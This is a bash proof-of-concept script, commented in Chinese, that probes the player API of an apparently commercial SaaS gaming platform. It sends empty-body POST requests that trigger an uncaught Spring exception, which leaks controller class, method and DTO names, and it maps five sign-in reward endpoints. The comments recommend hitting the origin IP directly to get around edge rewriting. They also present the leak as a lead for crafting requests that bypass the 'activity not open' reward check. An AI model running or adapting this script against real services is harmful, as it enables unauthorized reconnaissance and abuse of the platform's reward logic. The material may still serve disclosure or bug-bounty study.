#!/usr/bin/env bash
# saas-pro 系 H5 玩家端：空 body 触发未捕获 Spring 参数绑定异常 → 回显 Controller 完整方法签名
# 适用：/api/saas-player/*（org.springsaas.* 包名）
# 前置：一枚任意已登录 player 令牌（免费注册的零 KYC 账号即可）
# 红线：全程只发「空 body」POST，不进入业务分支 ⇒ 零写操作、零资金动作

HOST="https://<TARGET_HOST>"          # 主站域名；边缘改写时改直连源站：https://<ORIGIN_IP>:<PORT>
TOKEN="<PLAYER_TOKEN>"
ORIGIN="<TARGET_HOST>"                # 与 Host 同值

hdr=(
  -H "Host: $ORIGIN"
  -H "Origin-Domain: $ORIGIN"
  -H "Identity-Type: player"
  -H "Saas-Auth: bearer $TOKEN"
  -H "Authorization: bearer $TOKEN"   # 双头都带，任一认证通道可认
)
CURL=(curl -sk --noproxy '*' --tlsv1.2 --tls-max 1.2 -m 45)

# ── 0) 基线：同端点带 {}（正常业务分支）────────────────────────────────────
"${CURL[@]}" -X POST "$HOST/api/saas-player/h5/marketing/sgin/new/receive" "${hdr[@]}" \
  -H 'Content-Type: application/json;charset=UTF-8' --data-binary '{}' \
  -w '\n[%{http_code} %{size_download}B]\n'
# 期望：200 / 约 62B
# {"code":400,"success":false,"data":{},"msg":"活动未开启"}

# ── 1) 主判据：同一路径 body 置空（必须真空体，Content-Length: 0）───────────
"${CURL[@]}" -X POST "$HOST/api/saas-player/h5/marketing/sgin/new/receive" "${hdr[@]}" \
  -H 'Content-Type: application/json;charset=UTF-8' --data-binary "" \
  -w '\n[%{http_code} %{size_download}B]\n'
# 命中：200 / 约 299B
# {"code":400,"success":false,"data":{},"msg":"Required request body is missing: public
#  org.springsaas.core.tool.api.R<java.util.Map<java.lang.String, java.lang.Object>>
#  org.springsaas.player.controller.H5MarketingActivitiesController.sginNewReceive(
#  org.springsaas.activity.dto.PromoteSignInRuleDTO)"}

# ── 2) 同族 5 条签到端点批量测绘（同一 Controller / 同一 DTO）────────────────
for p in \
  sgin/new/receive \
  sgin/new/info \
  sgin/enable \
  sgin/in \
  sgin/newOld/enable
do
  printf '\n=== %s ===\n' "$p"
  "${CURL[@]}" -X POST "$HOST/api/saas-player/h5/marketing/$p" "${hdr[@]}" \
    -H 'Content-Type: application/json;charset=UTF-8' --data-binary "" \
    -w '\n[%{http_code} %{size_download}B]\n'
done

# ── 3) 阴性对照（证明不是全局错误页 / 不是路由兜底）────────────────────────
# 同账号其它端点空体：jack-pot → 404；redEnvelopes/in → 79B；receive-award / receive-all-award → 75B
# 全部只回业务文案或 No handler found，无一回显 Java 签名
# ⇒ 空 body 未捕获绑定异常是该 handler 独有特征

# ── 4) 泄露清单（逐字）──────────────────────────────────────────────────────
# 框架包     : org.springsaas.core.tool.api.R
# 控制器类   : org.springsaas.player.controller.H5MarketingActivitiesController
# 方法       : sginNewReceive
# 入参 DTO   : org.springsaas.activity.dto.PromoteSignInRuleDTO
# 返回泛型   : R<java.util.Map<java.lang.String, java.lang.Object>>

# ── 5) 影响边界 ─────────────────────────────────────────────────────────────
# 仅内部实现信息（类名/方法/类型），无凭据、无 PII、无数据读取、不可直接利用，定级 low。
# 价值在于：明确签到族 5 端点由同一 controller 承载、入参绑 PromoteSignInRuleDTO，
# 为后续构造合法 DTO 字段越过「活动未开启」判定提供线索
# （字段可从 H5 前端 chunk 的 R({cycleDay:e.awardNum}) 反推）。
# 证伪条件：空 body 返回统一通用错误或业务层「活动未开启」→ 本条不成立。